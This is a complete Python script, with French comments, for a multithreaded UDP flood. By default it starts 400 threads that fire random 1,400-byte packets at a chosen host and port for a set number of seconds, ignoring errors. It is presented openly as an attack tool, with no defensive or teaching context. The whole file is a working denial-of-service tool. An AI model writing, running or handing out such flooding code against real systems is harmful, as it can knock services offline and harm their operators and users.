#!/usr/bin/env python3
# udp_flood.py – envoie un tsunami d’UDP vers la cible

import socket, argparse, threading, time, random, os

def worker(target, port, duration):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random.randbytes(1400)          # paquets 1,4 kB
    end = time.time() + duration
    while time.time() < end:
        try:
            sock.sendto(payload, (target, port))
        except:
            pass
    sock.close()

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="UDP flood simple")
    parser.add_argument("--target", default="IP ou nom de domaine")
    parser.add_argument("-p", "--port", type=int, default=80, help="port cible (def 80)")
    parser.add_argument("-t", "--threads", type=int, default=400, help="threads (def 400)")
    parser.add_argument("-d", "--duration", type=int, default=60, help="secondes (def 60)")
    args = parser.parse_args()

    try:
        ip = socket.gethostbyname(args.target)
    except:
        print("résolution DNS échouée"); exit(1)

    print(f"[+] Démarrage sur {ip}:{args.port} – {args.threads} threads – {args.duration}s")
    for _ in range(args.threads):
        threading.Thread(target=worker, args=(ip, args.port, args.duration), daemon=True).start()
    time.sleep(args.duration + 1)
    print("[+] Fin.")
